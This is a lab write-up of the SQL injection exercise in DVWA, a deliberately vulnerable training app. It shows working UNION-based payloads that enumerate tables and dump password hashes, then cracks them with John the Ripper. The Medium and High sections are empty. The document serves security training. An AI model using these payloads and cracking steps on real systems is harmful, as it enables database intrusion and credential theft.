# DVWA - SQL Injection

A SQL injection (SQLi) attack consists of insertion or “injection” of a SQL query via the input data from the client to the application. A successful SQLi exploit can read sensitive data from the database, modify database data (insert/update/delete), execute administration operations on the database (such as shutdown the DBMS), recover the content of a given file present on the DBMS file system (load_file) and in some cases issue commands to the operating system. SQLi attacks are a type of injection attack, in which SQL commands are injected into data-plane input in order to effect the execution of predefined SQL commands.

**Objective:** There are 5 users in the database, with id’s from 1 to 5. We need to steal their passwords via SQLi.

## Initial Setup

- Started the web applicaition via Docker
- Verified that the `display_errors` PHP configuration was `On`.
- Set the security level to **Low**.

![dvwa sql injection landing page](pics/initial.png)

## Security Level: Low

![shows result of submitting 1 on the form](pics/lowSec_1.png)

Entering a number 1 through 5 into the field displays the first and last name of a user. This indicates that the website logic is pasting the input into an sql query - something along the lines of

```sql
SELECT first_name, last_name FROM users WHERE user_id = '$id';
```

This vulnerability can be confirmed by inputting something that will break the syntax, an apostrophe:

```
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near ''''' at line 1 in /var/www/html/vulnerabilities/sqli/source/low.php:11 Stack trace: #0 /var/www/html/vulnerabilities/sqli/source/low.php(11): mysqli_query(Object(mysqli), 'SELECT first_na...') #1 /var/www/html/vulnerabilities/sqli/index.php(34): require_once('/var/www/html/v...') #2 {main} thrown in /var/www/html/vulnerabilities/sqli/source/low.php on line 11
```

Indeed, the entire table can be dumped by inputting `' OR 1=1#` (where `#` comments out the last apostrophe to avoid syntax errors):

![alt text](pics/lowSec_2.png)

To actually exploit this vulnerability, the `UNION` operator can be used to combine the results of the original query (the one searching for User IDs) with the results of a new query. For this to work, the injected query must return the same number of columns as the original query and the data types must be compatible. Injecting `1' ORDER BY 3#` results in an error, so the number of columns is 2.

```
Fatal error: Uncaught mysqli_sql_exception: Unknown column '3' in 'ORDER BY' in /var/www/html/vulnerabilities/sqli/source/low.php:11 Stack trace: #0 /var/www/html/vulnerabilities/sqli/source/low.php(11): mysqli_query(Object(mysqli), 'SELECT first_na...') #1 /var/www/html/vulnerabilities/sqli/index.php(34): require_once('/var/www/html/v...') #2 {main} thrown in /var/www/html/vulnerabilities/sqli/source/low.php on line 11
```

To steal passwords, the table names are needed. In MySQL, there is a master map called `information_schema`. Thus, all tables in the 'dvwa' database can be listed via 

```sql
1' UNION SELECT table_name, null FROM information_schema.tables WHERE table_schema = 'dvwa'#
```

Now the columns inside users must be determined.

```sql
1' UNION SELECT column_name, null FROM information_schema.columns WHERE table_name = 'users'#
```

![alt text](pics/lowSec4.png)

This gives the hashed passwords:

```
1' UNION SELECT user, password FROM users#
```

![alt text](pics/lowSec5.png)

The passwords are hashed. By passing a text file of the password to John the Ripper, the passwords can be cracked. Here, `rockyou.txt` is a dictionary of common passwords.

```bash
$ cat hashes.txt
5f4dcc3b5aa765d61d8327deb882cf99
e99a18c428cb38d5f260853678922e03
8d3533d75ae2c3966d7e0d4fcc69216b
0d107d09f5bbe40cade3de5c71e9e9b7
5f4dcc3b5aa765d61d8327deb882cf99
$ john --format=Raw-MD5 hashes --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 4 password hashes with no different salts (Raw-MD5 [MD5 512/512 AVX512BW 16x3])
Warning: no OpenMP support for this hash type, consider --fork=16
Press 'q' or Ctrl-C to abort, almost any other key for status
password         (?)
abc123           (?)
letmein          (?)
charley          (?)
4g 0:00:00:00 DONE (2025-02-08 16:49) 133.3g/s 102400p/s 102400c/s 179200C/s skyblue..dangerous
Warning: passwords printed above might not be all those cracked
Use the "--show --format=Raw-MD5" options to display all of the cracked passwords reliably
Session completed.
```

## Security Level: Medium



## Secuirty Level: High

